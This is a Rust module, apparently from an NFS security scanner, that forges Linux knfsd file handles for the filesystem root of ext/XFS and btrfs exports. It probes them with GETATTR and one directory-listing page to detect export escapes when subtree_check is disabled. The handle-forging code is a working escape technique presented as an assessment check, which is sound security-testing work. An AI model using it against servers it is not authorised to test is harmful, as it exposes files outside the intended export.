//! SubtreeEscape (opt-in): forge Linux knfsd handles for the root of the export's filesystem
//! from the export root's own handle, as HvS nfs-security-tooling's `nfs_try_escape` does.
//! Without `subtree_check` knfsd accepts any handle on an exported filesystem, so a forged
//! filesystem-root handle that resolves to another directory proves the escape. Only GETATTR
//! and one READDIRPLUS page are sent; no file data is read.

use std::collections::HashSet;
use std::time::Duration;

use tokio::time::timeout;

use crate::core::inventory::CheckStatus;
use crate::nfs::{DirEntry, NfsAttrs, NfsError, NfsFh, NfsOps, NfsVersion};

/// knfsd `fh_fsid_type` and the length of the fsid that follows the 4-byte header.
const FSID_LENS: [(u8, usize); 8] = [
    (0, 8),
    (1, 4),
    (2, 12),
    (3, 8),
    (4, 8),
    (5, 8),
    (6, 16),
    (7, 24),
];
pub const MAX_FORGED: usize = 18;
const EXT_ROOT_INODES: [u32; 2] = [2, 128];
const FILEID_INO32_GEN_PARENT: u8 = 2;
const FILEID_BTRFS_WITHOUT_PARENT: u8 = 0x4d;
const BTRFS_FIRST_FREE_OBJECTID: u64 = 256;
const BTRFS_FS_TREE: u64 = 5;
const BTRFS_SUBVOLUMES: std::ops::RangeInclusive<u64> = 256..=271;
const SHOWN_NAMES: usize = 8;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct KnfsdFh<'a> {
    pub fsid_type: u8,
    pub fileid_type: u8,
    /// Version, auth type, fsid type, fileid type and the fsid.
    pub head: &'a [u8],
}

/// A version-1 knfsd handle with AUTH_NONE and a known fsid type, long enough for its fsid.
#[must_use]
pub fn parse_knfsd_fh(fh: &[u8]) -> Option<KnfsdFh<'_>> {
    let [1, 0, fsid_type, fileid_type, ..] = *fh else {
        return None;
    };
    let (_, len) = FSID_LENS.iter().find(|(t, _)| *t == fsid_type)?;
    Some(KnfsdFh {
        fsid_type,
        fileid_type,
        head: fh.get(..4 + len)?,
    })
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FsFamily {
    FsRoot,
    ExtXfs,
    Btrfs,
    Other(u8),
}

#[must_use]
pub const fn fs_family(fileid_type: u8) -> FsFamily {
    match fileid_type {
        0 => FsFamily::FsRoot,
        1 | 2 | 0x81 => FsFamily::ExtXfs,
        0x4d..=0x4f => FsFamily::Btrfs,
        t => FsFamily::Other(t),
    }
}

/// ExtXfs: inode 2 and 128 as `FILEID_INO32_GEN_PARENT` (ino, 0, ino, 0, little-endian u32s).
/// Btrfs: the subvolume root directory (objectid 256) of tree 5 and of subvolumes 256..=271
/// as `FILEID_BTRFS_WITHOUT_PARENT` (objectid u64, root u64, generation 0 u32).
#[must_use]
pub fn forge_root_handles(fh: &KnfsdFh<'_>, family: FsFamily) -> Vec<(String, NfsFh)> {
    let with_type = |t: u8| {
        let mut b = fh.head.to_vec();
        b[3] = t;
        b
    };
    match family {
        FsFamily::ExtXfs => EXT_ROOT_INODES
            .iter()
            .map(|ino| {
                let mut b = with_type(FILEID_INO32_GEN_PARENT);
                for word in [*ino, 0, *ino, 0] {
                    b.extend_from_slice(&word.to_le_bytes());
                }
                (format!("inode {ino}"), NfsFh::new(b))
            })
            .collect(),
        FsFamily::Btrfs => std::iter::once(BTRFS_FS_TREE)
            .chain(BTRFS_SUBVOLUMES)
            .map(|root| {
                let mut b = with_type(FILEID_BTRFS_WITHOUT_PARENT);
                b.extend_from_slice(&BTRFS_FIRST_FREE_OBJECTID.to_le_bytes());
                b.extend_from_slice(&root.to_le_bytes());
                b.extend_from_slice(&0u32.to_le_bytes());
                (format!("btrfs root {root}"), NfsFh::new(b))
            })
            .collect(),
        FsFamily::FsRoot | FsFamily::Other(_) => Vec::new(),
    }
}

#[must_use]
pub fn listing_escapes(export_names: &[String], forged_names: &[String]) -> bool {
    let known: HashSet<&str> = export_names.iter().map(String::as_str).collect();
    export_names.len().abs_diff(forged_names.len()) > 3
        || forged_names.iter().any(|n| !known.contains(n.as_str()))
}

/// The handles to try, or the verdict when no session is needed. `first_page` is the export root's
/// listing.
pub fn plan_escape(
    version: NfsVersion,
    root_fh: &NfsFh,
    root_attrs: Option<&NfsAttrs>,
    first_page: &[DirEntry],
) -> Result<Vec<(String, NfsFh)>, (CheckStatus, String)> {
    let stop = |s, why: String| Err((s, why));
    if version == NfsVersion::V4 {
        return stop(
            CheckStatus::Inconclusive,
            "requires NFSv3 file handles; not tested over NFSv4".to_owned(),
        );
    }
    let Some(root) = parse_knfsd_fh(root_fh.as_bytes()) else {
        return stop(
            CheckStatus::Inconclusive,
            "file handle is not Linux knfsd format".to_owned(),
        );
    };
    // knfsd encodes every export root as FILEID_ROOT, so only an entry shows the family;
    // whether the export is its filesystem's root is decided by inode below.
    let fileid_type = first_page
        .iter()
        .find_map(|e| parse_knfsd_fh(e.fh.as_bytes()))
        .map_or(root.fileid_type, |h| h.fileid_type);
    let family = match fs_family(fileid_type) {
        FsFamily::FsRoot => {
            return stop(
                CheckStatus::Inconclusive,
                "no entry in the export root's first page shows the filesystem's handle type"
                    .to_owned(),
            );
        }
        f => f,
    };
    match (family, root_attrs) {
        (FsFamily::Other(t), _) => stop(
            CheckStatus::Inconclusive,
            format!("unsupported filesystem handle type 0x{t:02x}"),
        ),
        (_, None) => stop(
            CheckStatus::Inconclusive,
            "export root attributes unavailable".to_owned(),
        ),
        (FsFamily::ExtXfs, Some(a))
            if EXT_ROOT_INODES.iter().any(|i| u64::from(*i) == a.fileid) =>
        {
            stop(
                CheckStatus::NotApplicable,
                format!("export is the root of its filesystem (inode {})", a.fileid),
            )
        }
        _ => Ok(forge_root_handles(&root, family)),
    }
}

enum Probe<T> {
    Rejected,
    Lost(String),
    Ok(T),
}

async fn probe<T>(
    label: &str,
    op_limit: Duration,
    fut: impl Future<Output = Result<T, NfsError>>,
) -> Probe<T> {
    match timeout(op_limit, fut).await {
        Ok(Ok(v)) => Probe::Ok(v),
        Ok(Err(e)) if e.poisons_connection() => Probe::Lost(format!(
            "connection lost while probing the forged {label} handle: {e}"
        )),
        Ok(Err(_)) => Probe::Rejected,
        Err(_) => Probe::Lost(format!(
            "probing the forged {label} handle timed out after {op_limit:?}"
        )),
    }
}

/// `s` runs as the primary identity.
pub async fn try_escape(
    s: &mut dyn NfsOps,
    forged: &[(String, NfsFh)],
    root_attrs: &NfsAttrs,
    export_names: &[String],
    op_limit: Duration,
) -> (CheckStatus, String) {
    let own = (root_attrs.fsid, root_attrs.fileid);
    for (label, fh) in forged {
        let attrs = match probe(label, op_limit, s.getattr(fh)).await {
            Probe::Ok(a) => a,
            Probe::Rejected => continue,
            Probe::Lost(why) => return (CheckStatus::Inconclusive, why),
        };
        if !attrs.is_dir() || (attrs.fsid, attrs.fileid) == own {
            continue;
        }
        let page = match probe(label, op_limit, s.readdir_page(fh, None)).await {
            Probe::Ok(p) => p,
            Probe::Rejected => continue,
            Probe::Lost(why) => return (CheckStatus::Inconclusive, why),
        };
        let names: Vec<String> = page
            .entries
            .iter()
            .map(|e| e.name.to_escaped().into_owned())
            .collect();
        if listing_escapes(export_names, &names) {
            let mut shown = names[..names.len().min(SHOWN_NAMES)].join(", ");
            if names.len() > SHOWN_NAMES {
                shown.push('…');
            }
            return (
                CheckStatus::Confirmed,
                format!("forged {label} handle accepted; filesystem root lists: {shown}"),
            );
        }
    }
    let tried: Vec<&str> = forged.iter().map(|(l, _)| l.as_str()).collect();
    (
        CheckStatus::NotDetected,
        format!(
            "forged filesystem-root handles rejected: subtree_check enabled or layout not recognised; tried {}",
            tried.join(", ")
        ),
    )
}
